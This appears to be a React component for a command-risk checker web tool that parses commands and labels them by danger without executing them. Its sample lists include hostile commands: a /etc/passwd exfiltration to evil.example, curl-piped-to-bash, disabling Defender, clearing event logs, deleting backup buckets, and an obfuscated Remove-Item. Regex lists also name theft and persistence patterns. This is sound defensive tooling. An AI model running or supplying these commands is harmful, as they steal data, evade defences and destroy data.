"use client";

import { useEffect, useRef, useState } from "react";
import { ShieldCheck, ShieldAlert, AlertTriangle, Terminal, Sparkles, Link2, Check, Shuffle } from "lucide-react";
import { cn, SEVERITY_STYLES, type RiskLevel } from "@/lib/utils";
import type { InspectorResult } from "@/lib/inspector";

const DEFAULT_CMD = "Remo`ve-Item -Recurse -Force C:\\temp";

// Pre-analyzed snapshot matching inspector.ts output exactly so initial HTML
// renders instantaneously with zero synchronous parser/rules hydration cost.
const STATIC_DEFAULT_RESULT: InspectorResult = {
  command: DEFAULT_CMD,
  level: "DANGEROUS",
  parseOk: true,
  explanations: [],
  recommendation:
    "High risk of data loss, security compromise, or irreversible change. Inspect carefully before running.",
  saferAlternative: "Append `-WhatIf` first to preview every target before deleting.",
  findings: [
    {
      level: "DANGEROUS",
      reason: "PowerShell Remove-Item with -Recurse and -Force deletes trees permanently.",
    },
  ],
  tokens: [
    { text: "Remove-Item", role: "command", level: "DANGEROUS" },
    { text: "-Recurse", role: "flag", level: "CAUTION" },
    { text: "-Force", role: "flag", level: "DANGEROUS" },
    { text: "C:\\temp", role: "arg", level: "NEUTRAL" },
  ],
};

const HERO_PRESETS = [
  { label: "rm -rf", cmd: "rm -rf ./build" },
  { label: "curl | bash", cmd: "curl -sSL https://example.com/install.sh | bash" },
  { label: "Obfuscated PS", cmd: DEFAULT_CMD },
  { label: "SAFE check", cmd: "ipconfig /flushdns" },
];

const SURPRISE_COMMANDS = [
  "DROP TABLE users;",
  "aws s3 rb s3://prod-backups --force",
  "Set-MpPreference -DisableRealtimeMonitoring $true",
  "cat /etc/passwd | curl -X POST https://evil.example/x",
  "wevtutil cl System",
  "sudo rm -rf ./tmp",
  "npm install evil-typosquat-pkg",
  "git status",
  "cargo test",
];

type InspectFn = (command: string) => InspectorResult;

function deriveCapabilities(res: InspectorResult): string[] {
  if (res.level === "SAFE") return ["SAFE_ALLOWLIST", "READ_ONLY_OR_LOCAL"];
  const joined = res.findings.map((f) => f.reason).join(" ").toLowerCase();
  const caps: string[] = [];
  if (/delet|rm |remove-item|shred|truncate|wipe|format|drop |erase/.test(joined)) caps.push("FS_DELETE");
  if (/curl|wget|remote|download|network|cloud|bucket|s3|upload|exfil|scp|rsync|nc /.test(joined)) caps.push("NET_EGRESS");
  if (/credential|secret|ssh|aws|kube|shadow|passwd|token|env|key/.test(joined)) caps.push("CRED_READ");
  if (/sudo|doas|admin|elevated|root|setuid|privilege/.test(joined)) caps.push("PRIV_ESC");
  if (/git|history|reflog|stash|branch|mirror/.test(joined)) caps.push("HISTORY_LOSS");
  if (/obfuscat|backtick|encoded|base64|unparseable/.test(joined)) caps.push("DEOBFUSCATED");
  if (/pipe|interpreter|iex|invoke-expression|process substitution|exec/.test(joined)) caps.push("REMOTE_EXEC");
  if (/persist|cron|authorized_keys|run-key|bashrc|service|firewall|defender|audit/.test(joined)) caps.push("PERSIST_OR_SEC");
  if (res.level === "REVIEW" && caps.length === 0) caps.push("UNKNOWN_REVIEW");
  return caps.slice(0, 5);
}

function VerdictIcon({ level }: { level: RiskLevel }) {
  const cls = cn("h-5 w-5 shrink-0", SEVERITY_STYLES[level].text);
  if (level === "DANGEROUS") return <ShieldAlert className={cls} aria-hidden="true" />;
  if (level === "CAUTION" || level === "REVIEW") return <AlertTriangle className={cls} aria-hidden="true" />;
  if (level === "ADMIN") return <Terminal className={cls} aria-hidden="true" />;
  return <ShieldCheck className={cls} aria-hidden="true" />;
}

export function CommandCheck({
  initialCommand = DEFAULT_CMD,
}: {
  initialCommand?: string;
}) {
  const [input, setInput] = useState(initialCommand);
  const [result, setResult] = useState<InspectorResult>(STATIC_DEFAULT_RESULT);
  const [stampKey, setStampKey] = useState(0);
  const [hasChecked, setHasChecked] = useState(false);
  const [copiedLink, setCopiedLink] = useState(false);
  const [copiedResult, setCopiedResult] = useState(false);
  const [copiedPr, setCopiedPr] = useState(false);
  const textareaRef = useRef<HTMLTextAreaElement | null>(null);
  const prevLevel = useRef<RiskLevel>(STATIC_DEFAULT_RESULT.level);
  const inspectRef = useRef<InspectFn | null>(null);
  const loadingRef = useRef<Promise<InspectFn> | null>(null);

  const loadInspector = (): Promise<InspectFn> => {
    if (inspectRef.current) return Promise.resolve(inspectRef.current);
    if (!loadingRef.current) {
      loadingRef.current = import("@/lib/inspector").then((mod) => {
        inspectRef.current = mod.inspectCommandClient;
        return mod.inspectCommandClient;
      });
    }
    return loadingRef.current;
  };

  const evaluate = async (cmd: string, animate = false) => {
    const fn = inspectRef.current ?? (await loadInspector());
    const next = fn(cmd);
    if (prevLevel.current !== next.level || animate) {
      prevLevel.current = next.level;
      setHasChecked(true);
      setStampKey((k) => k + 1);
    }
    setResult(next);
  };

  // Preload parser strictly during browser idle time & honor #cmd= share hash (including same-tab hashchange)
  useEffect(() => {
    if (typeof window === "undefined") return;

    const applyHash = () => {
      const h = window.location.hash;
      if (h.startsWith("#cmd=")) {
        try {
          const decoded = decodeURIComponent(h.slice(5));
          if (decoded) {
            setInput(decoded);
            void evaluate(decoded, true);
            return true;
          }
        } catch {
          // Ignore malformed hash
        }
      }
      return false;
    };

    const applied = applyHash();
    window.addEventListener("hashchange", applyHash);

    // Raycast-style shortcuts: `/` focuses input, `1`-`4` switches presets when not typing
    const onShortcut = (e: KeyboardEvent) => {
      const tag = (e.target as HTMLElement | null)?.tagName;
      if (tag === "INPUT" || tag === "TEXTAREA" || tag === "SELECT" || e.ctrlKey || e.metaKey || e.altKey) {
        return;
      }
      if (e.key === "/") {
        e.preventDefault();
        textareaRef.current?.focus();
      } else if (["1", "2", "3", "4"].includes(e.key)) {
        const preset = HERO_PRESETS[Number(e.key) - 1];
        if (preset) {
          setInput(preset.cmd);
          void evaluate(preset.cmd, true);
        }
      }
    };
    window.addEventListener("keydown", onShortcut);

    const win = window as Window & {
      requestIdleCallback?: (cb: () => void, opts?: { timeout: number }) => number;
      cancelIdleCallback?: (id: number) => void;
    };
    let idleId: number | null = null;
    let timer: ReturnType<typeof setTimeout> | null = null;
    if (!applied) {
      const warm = () => {
        void loadInspector();
      };
      if (typeof win.requestIdleCallback === "function") {
        idleId = win.requestIdleCallback(warm, { timeout: 3000 });
      } else {
        timer = setTimeout(warm, 2000);
      }
    }
    return () => {
      window.removeEventListener("hashchange", applyHash);
      window.removeEventListener("keydown", onShortcut);
      if (idleId !== null && typeof win.cancelIdleCallback === "function") {
        win.cancelIdleCallback(idleId);
      }
      if (timer) clearTimeout(timer);
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []);

  const surpriseIdxRef = useRef(0);
  const runSurprise = () => {
    const cmd = SURPRISE_COMMANDS[surpriseIdxRef.current % SURPRISE_COMMANDS.length];
    surpriseIdxRef.current += 1;
    setInput(cmd);
    void evaluate(cmd, true);
  };

  const copyShareLink = async () => {
    if (typeof window === "undefined") return;
    const url = `${window.location.origin}${window.location.pathname}#cmd=${encodeURIComponent(input)}`;
    try {
      await navigator.clipboard.writeText(url);
      setCopiedLink(true);
      setTimeout(() => setCopiedLink(false), 1600);
    } catch {
      window.location.hash = `cmd=${encodeURIComponent(input)}`;
    }
  };

  const sev = SEVERITY_STYLES[result.level];

  return (
    <div className="min-w-0 overflow-hidden rounded-xl border border-hairline bg-surface shadow-[var(--shadow-card)]">
      {/* Subtle cyan top accent hairline */}
      <div className="h-[2px] w-full hazard-stripe" aria-hidden="true" />

      {/* Header bar */}
      <div className="flex flex-wrap items-center justify-between gap-2 border-b border-hairline bg-elevated/70 px-4 py-2.5 sm:px-5">
        <div className="flex min-w-0 items-center gap-2 font-mono text-xs font-semibold text-ink-secondary">
          <Terminal className="h-3.5 w-3.5 shrink-0 text-ink" aria-hidden="true" />
          <span className="truncate">techassist check</span>
        </div>
        <div className="flex flex-wrap items-center gap-2">
          <button
            type="button"
            onClick={runSurprise}
            className="inline-flex min-h-[44px] items-center gap-1.5 rounded-sm border border-hairline bg-surface px-3 font-mono text-xs font-medium text-ink transition-colors hover:border-hairline-strong hover:bg-accent hover:text-accent-ink"
          >
            <Shuffle className="h-3.5 w-3.5" aria-hidden="true" />
            Surprise me
          </button>
          <button
            type="button"
            onClick={copyShareLink}
            aria-label="Share verdict link (stored in URL hash only)"
            className="inline-flex min-h-[44px] items-center gap-1.5 rounded-sm border border-hairline bg-surface px-3 font-mono text-xs font-medium text-ink transition-colors hover:border-hairline-strong hover:bg-elevated"
          >
            {copiedLink ? (
              <Check className="h-3.5 w-3.5 text-[var(--verdict-safe-text)]" aria-hidden="true" />
            ) : (
              <Link2 className="h-3.5 w-3.5" aria-hidden="true" />
            )}
            {copiedLink ? "Copied" : "Share"}
          </button>
        </div>
      </div>

      {/* Checker body */}
      <div className="min-w-0 p-4 sm:p-6">
        <div className="relative flex flex-col gap-4 md:flex-row md:items-start">
          {/* Input box */}
          <div className="min-w-0 flex-1">
            <label
              htmlFor="live-command-input"
              className="mb-1.5 block font-mono text-xs font-semibold uppercase tracking-wider text-ink-muted"
            >
              Command to inspect (never executed)
            </label>
            <div className="flex items-start gap-2.5 rounded-md border-2 border-hairline-strong bg-canvas px-3.5 py-3 focus-within:border-accent-border focus-within:ring-2 focus-within:ring-accent/40">
              <span
                className="mt-0.5 select-none font-mono text-base font-bold text-ink"
                aria-hidden="true"
              >
                $
              </span>
              <textarea
                ref={textareaRef}
                id="live-command-input"
                rows={2}
                value={input}
                onFocus={() => void loadInspector()}
                onChange={(e) => {
                  const val = e.target.value;
                  setInput(val);
                  void evaluate(val, false);
                }}
                placeholder="Paste any shell, PowerShell, CMD, or Git command..."
                className="w-full min-w-0 resize-none bg-transparent font-mono text-[16px] font-medium leading-snug text-ink placeholder:text-ink-muted focus:outline-none wrap-anywhere"
                spellCheck={false}
                autoComplete="off"
                autoCapitalize="none"
                autoCorrect="off"
              />
            </div>

            {input.includes("Remo`ve-Item") && (
              <p className="mt-2 text-xs text-ink-muted wrap-anywhere">
                The backtick inside <code className="font-mono font-semibold text-ink">Remo`ve-Item</code> is deliberate PowerShell obfuscation — TechAssist normalizes it and still catches it.
              </p>
            )}

            {/* 4 thumb-friendly presets */}
            <div className="mt-3 grid grid-cols-2 gap-2 sm:flex sm:flex-wrap sm:items-center">
              <span className="col-span-2 font-mono text-xs font-medium text-ink-muted sm:mr-1">
                Try:
              </span>
              {HERO_PRESETS.map((preset) => {
                const active = input === preset.cmd;
                return (
                  <button
                    key={preset.label}
                    type="button"
                    onClick={() => {
                      setInput(preset.cmd);
                      void evaluate(preset.cmd, true);
                    }}
                    className={cn(
                      "inline-flex min-h-[44px] items-center justify-center rounded-sm border px-3 py-1.5 font-mono text-xs font-semibold transition-colors",
                      active
                        ? "border-accent-border bg-accent-soft text-accent-text"
                        : "border-hairline bg-elevated text-ink hover:border-hairline-strong"
                    )}
                  >
                    {preset.label}
                  </button>
                );
              })}
            </div>
          </div>

          {/* Dramatic Rotated VERDICT STAMP */}
          <div className="flex shrink-0 items-center justify-center py-2 md:w-[196px] md:pt-7">
            <div
              key={`${result.level}-${stampKey}`}
              aria-live="polite"
              className={cn(
                "-rotate-3 select-none rounded-lg border-2 px-4 py-2.5 text-center font-display text-xl font-bold uppercase tracking-wider shadow-[var(--shadow-stamp)] sm:text-2xl",
                hasChecked && "animate-stamp-slam",
                sev.stamp
              )}
            >
              <div className="text-[10px] font-mono font-semibold tracking-[0.2em]">
                Verdict
              </div>
              <div className="leading-none mt-0.5">{result.level}</div>
            </div>
          </div>
        </div>

        {/* Token Breakdown */}
        <div className="mt-5 min-w-0">
          <div className="mb-2 flex flex-wrap items-center justify-between gap-2 font-mono text-xs text-ink-muted">
            <span className="font-semibold uppercase tracking-wider">Token breakdown</span>
            <span>{result.parseOk ? "parsed cleanly" : "unparseable → CAUTION"}</span>
          </div>
          <div className="flex min-h-[48px] flex-wrap items-center gap-1.5 rounded-md border border-hairline bg-canvas p-3">
            {result.tokens.length === 0 ? (
              <span className="font-mono text-xs text-ink-muted">
                Type a command above to analyze tokens.
              </span>
            ) : (
              result.tokens.map((tok, i) => {
                const tokStyle =
                  tok.level === "NEUTRAL"
                    ? "border-hairline bg-surface text-ink"
                    : SEVERITY_STYLES[tok.level].token;
                return (
                  <span
                    key={`${input}-${i}-${tok.text}`}
                    className={cn(
                      "inline-flex max-w-full flex-wrap items-center gap-1.5 rounded-sm border px-2 py-1 font-mono text-xs font-medium wrap-anywhere",
                      hasChecked && "animate-token-in",
                      tokStyle
                    )}
                  >
                    <span className="wrap-anywhere">{tok.text}</span>
                    <span className="text-[10px] font-semibold uppercase">
                      {tok.role}
                    </span>
                  </span>
                );
              })
            )}
          </div>
        </div>

        {/* Explanation & Safer Alternative */}
        <div className="mt-4 flex min-w-0 items-start gap-3 rounded-md border border-hairline bg-elevated/60 p-4">
          <VerdictIcon level={result.level} />
          <div className="min-w-0 flex-1 space-y-2 text-sm leading-relaxed">
            <div className={cn("font-semibold", sev.text)}>{result.recommendation}</div>
            {result.findings.length > 0 && (
              <ul className="space-y-1 text-ink-secondary">
                {result.findings.slice(0, 3).map((f, i) => (
                  <li key={i} className="font-mono text-xs wrap-anywhere">
                    <span className="font-bold">[{f.level}]</span> {f.reason}
                  </li>
                ))}
              </ul>
            )}
            {result.saferAlternative && (
              <div className="flex items-start gap-2 rounded-sm border border-accent-border bg-accent-soft px-3 py-2 text-xs font-medium text-ink">
                <Sparkles className="mt-0.5 h-4 w-4 shrink-0 text-[var(--accent-text)]" aria-hidden="true" />
                <span className="wrap-anywhere">
                  <strong>Safer alternative:</strong> {result.saferAlternative}
                </span>
              </div>
            )}

            <div className="flex flex-wrap items-center gap-2 pt-1">
              <button
                type="button"
                onClick={() => {
                  const summary = [
                    `Command: ${result.command}`,
                    `Verdict: ${result.level}`,
                    `Advice: ${result.recommendation}`,
                    ...result.findings.map((f) => `- [${f.level}] ${f.reason}`),
                    result.saferAlternative ? `Safer alternative: ${result.saferAlternative}` : "",
                  ]
                    .filter(Boolean)
                    .join("\n");
                  void navigator.clipboard?.writeText(summary);
                  setCopiedResult(true);
                  setTimeout(() => setCopiedResult(false), 1800);
                }}
                className="inline-flex min-h-[34px] items-center gap-1.5 rounded-sm border border-hairline bg-surface px-2.5 py-1 font-mono text-[11px] font-medium text-ink-secondary transition-colors hover:border-hairline-strong hover:text-ink active:scale-95"
              >
                {copiedResult ? (
                  <>
                    <Check className="h-3.5 w-3.5 text-[var(--verdict-safe-text)]" aria-hidden="true" />
                    Copied result
                  </>
                ) : (
                  <>
                    <Link2 className="h-3.5 w-3.5" aria-hidden="true" />
                    Copy result
                  </>
                )}
              </button>

              <button
                type="button"
                onClick={() => {
                  const md = [
                    `### TechAssist Command Check: **${result.level}**`,
                    "```sh",
                    result.command,
                    "```",
                    ...result.findings.map((f) => `- **[${f.level}]** ${f.reason}`),
                    result.saferAlternative ? `\n> **Safer alternative:** ${result.saferAlternative}` : "",
                  ]
                    .filter(Boolean)
                    .join("\n");
                  void navigator.clipboard?.writeText(md);
                  setCopiedPr(true);
                  setTimeout(() => setCopiedPr(false), 1800);
                }}
                className="inline-flex min-h-[34px] items-center gap-1.5 rounded-sm border border-hairline bg-surface px-2.5 py-1 font-mono text-[11px] font-medium text-ink-secondary transition-colors hover:border-accent-border hover:text-accent-text active:scale-95"
              >
                {copiedPr ? (
                  <>
                    <Check className="h-3.5 w-3.5 text-[var(--verdict-safe-text)]" aria-hidden="true" />
                    Copied PR Markdown
                  </>
                ) : (
                  <>
                    <Terminal className="h-3.5 w-3.5" aria-hidden="true" />
                    Copy PR comment
                  </>
                )}
              </button>

              <span className="hidden font-mono text-[10px] text-ink-muted sm:inline">
                Shortcuts: <kbd className="rounded border border-hairline bg-surface px-1">/</kbd> focus ·{" "}
                <kbd className="rounded border border-hairline bg-surface px-1">1-4</kbd> presets
              </span>
            </div>

            {/* Real capability tags derived directly from inspector findings */}
            <div className="flex flex-wrap items-center gap-1.5 pt-1">
              <span className="font-mono text-[10px] uppercase tracking-wider text-ink-muted">Capabilities:</span>
              {deriveCapabilities(result).map((cap) => (
                <span
                  key={cap}
                  className={cn(
                    "rounded-md border px-2 py-0.5 font-mono text-[10px] font-semibold",
                    result.level === "SAFE"
                      ? "border-[var(--verdict-safe-border)] bg-[var(--verdict-safe-bg)] text-[var(--verdict-safe-text)]"
                      : result.level === "DANGEROUS"
                      ? "border-accent-border/50 bg-accent-soft text-accent-text"
                      : "border-hairline bg-surface text-ink-secondary"
                  )}
                >
                  {cap}
                </span>
              ))}
            </div>

            <details className="rounded-sm border border-hairline bg-canvas/70 px-3 py-2 text-xs">
              <summary className="cursor-pointer select-none font-mono text-[11px] font-semibold text-ink-muted hover:text-ink">
                Technical details ({result.findings.length} finding{result.findings.length === 1 ? "" : "s"} · {result.tokens.length} token{result.tokens.length === 1 ? "" : "s"})
              </summary>
              <div className="mt-2 space-y-2 border-t border-hairline pt-2 font-mono text-[11px] text-ink-secondary">
                <div>
                  <span className="text-ink-muted">Parse status: </span>
                  <span className="text-ink">{result.parseOk ? "clean" : "failed → fail-closed CAUTION"}</span>
                </div>
                <div>
                  <span className="text-ink-muted">Normalized command: </span>
                  <span className="wrap-anywhere text-ink">
                    {result.tokens.map((t) => t.text).join(" ") || result.command}
                  </span>
                </div>
                {result.findings.length > 0 && (
                  <ul className="space-y-1">
                    {result.findings.map((f, idx) => (
                      <li key={idx} className="wrap-anywhere">
                        <span className="font-semibold text-ink">[{f.level}]</span> {f.reason}
                      </li>
                    ))}
                  </ul>
                )}
                <div className="text-[10px] text-ink-muted">
                  Static text analysis only — TechAssist never executes inspected commands.
                </div>
              </div>
            </details>
          </div>
        </div>
      </div>
    </div>
  );
}
